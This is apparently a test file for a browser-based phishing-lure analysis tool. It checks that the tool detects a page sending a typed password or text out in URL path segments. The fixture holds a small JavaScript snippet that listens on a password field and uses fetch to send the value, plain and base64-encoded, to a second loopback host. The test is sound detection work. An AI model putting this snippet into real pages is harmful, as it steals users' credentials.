'use strict';
require('./safe-port'); // a random port Chromium refuses (net::ERR_UNSAFE_PORT) is asked again
// Typed text in an address path: when the field is filled, the page requests <other>/c/<value URL-encoded>/x.gif and
// <other>/b/<base64 of the value>.gif (no query, no body). Recorded twice: a password field (matched live, in memory: both requests,
// the base64 one with its file extension, the path withheld in the finding) and an ordinary text field (matched from the journal as a
// whole path segment). The cases verify. Loopback only (127.0.0.1 and 127.0.0.2).
const assert = require('node:assert'); const { verifyCase } = require('../lib/case-verifier');
const http = require('http'); const { spawn } = require('child_process'); const fs = require('fs'); const path = require('path'); const zlib = require('zlib');
const NL = String.fromCharCode(10); const TYPED = 'Fwr.Test.q7k2@example.invalid';
const root = path.join(__dirname, '..'); const bin = path.join(root, 'node_modules', 'electron', 'dist', process.platform === 'win32' ? 'electron.exe' : process.platform === 'darwin' ? 'Electron.app/Contents/MacOS/Electron' : 'electron');
function record(kind) {
  return new Promise((resolve, reject) => {
    const hits = []; const sink = http.createServer((q, s) => { hits.push(q.url.split('/')[1]); s.end(''); });
    sink.listen(0, '127.0.0.2', () => {
      const X = 'http://127.0.0.2:' + sink.address().port;
      const field = kind === 'password' ? '<input type="password" id="f" name="pw" autocomplete="current-password">' : '<input type="text" id="f" name="note" autocomplete="off">';
      const js = 'var sent = false; document.getElementById("f").addEventListener("input", function (e) { var v = e.target.value; if (sent || v.length < ' + TYPED.length + ') return; sent = true; fetch("' + X + '/c/" + encodeURIComponent(v) + "/x.gif", { mode: "no-cors" }); fetch("' + X + '/b/" + btoa(v) + ".gif", { mode: "no-cors" }); });';
      const PAGE = '<!doctype html><html><body><form>' + field + '</form><script>' + js + '</script></body></html>';
      const srv = http.createServer((q, s) => { if (q.url === '/') { s.setHeader('content-type', 'text/html'); return s.end(PAGE); } s.end(''); });
      srv.listen(0, '127.0.0.1', () => {
        const env = { ...process.env, FWR_LURE: JSON.stringify({ id: 'path-exfil-' + kind, url: 'http://127.0.0.1:' + srv.address().port + '/' }), FWR_LURE_NO_CLICK: '1', FWR_LURE_AFTER_TYPE_MS: '4000', FWR_LURE_TYPE: TYPED, FWR_LURE_TYPE_FIELD: kind };
        const child = spawn(bin, [path.join(root, 'tools', 'live-lure-run.js')], { env, cwd: root }); let log = ''; child.stdout.on('data', (d) => { log += d; }); child.stderr.on('data', (d) => { log += d; });
        child.on('exit', (code) => { srv.close(); sink.close(); const m = log.match(/"case_id":"(CASE-[^"]+)"/); if (code !== 0 || !m) return reject(new Error(kind + ': exit ' + code + ' ' + log.slice(-1500))); resolve({ dir: path.join(root, 'test-artifacts', 'live-cases', m[1]), id: m[1], hits }); });
      });
    });
  });
}
(async () => {
  const dirs = []; try {
    const M = require('../lib/case-model'); const out = {};
    for (const kind of ['password', 'text']) {
      const r = await record(kind); dirs.push(r.dir); assert.deepEqual(r.hits.sort(), ['b', 'c'], kind + ': the server got both requests');
      const lines = zlib.gunzipSync(fs.readFileSync(path.join(r.dir, 'events.ndjson.gz'))).toString().split(NL).filter(Boolean); const ev = lines.map(JSON.parse);
      const model = M.buildCaseModel({ manifest: { case_id: r.id }, events: ev, artifacts: [] });
      if (kind === 'password') {
        const f = ev.filter((e) => e.type === 'typed-secret-sent' && e.where === 'in a path segment of the address'); const encs = f.map((e) => e.encoding).sort();
        assert.deepEqual(encs, ['as written', 'base64'], 'both requests, the base64 one with its file extension: ' + JSON.stringify(f.map((e) => [e.encoding, e.url])));
        assert.ok(f.every((e) => /[[]path withheld/.test(e.url) && e.whole_value), 'the path is withheld in each finding');
        for (const l of lines.filter((x) => x.includes('"typed-secret-sent"'))) assert.ok(!l.includes('q7k2') && !l.includes('RndyLlRlc3Q'), 'no finding holds a form of the value');
        out.password = encs;
      } else {
        const fl = M.deriveDataFlows(model, ev).flows.filter((x) => x.source.kind === 'typed' && x.where === 'in a path segment of the address'); assert.ok(fl.length === 1 && fl[0].count === 2 && fl[0].host === '127.0.0.2', 'text: ' + JSON.stringify(fl.map((x) => [x.host, x.encoding, x.count])));
        const o = M.deriveObservations(model, ev).find((x) => x.id === 'typed-text-sent-while-typing'); assert.ok(o && /2 request[(]s[)] carried the text in a path segment of the address/.test(o.detail), 'text observation: ' + (o && o.detail));
        out.text = fl[0].count;
      }
      const v = await verifyCase(r.dir); assert.equal(v.valid, true, kind + ': the case verifies');
    }
    console.log(JSON.stringify({ ok: true, test: 'typed text in an address path', ...out }));
  } catch (e) { console.error(e); process.exitCode = 1; } finally { if (!process.env.FWR_KEEP_LIVE_CASE) for (const d of dirs) for (const p of [d, d + '.webcase.zip', d + '.webcase.zip.sha256']) fs.rmSync(p, { recursive: true, force: true }); }
})();
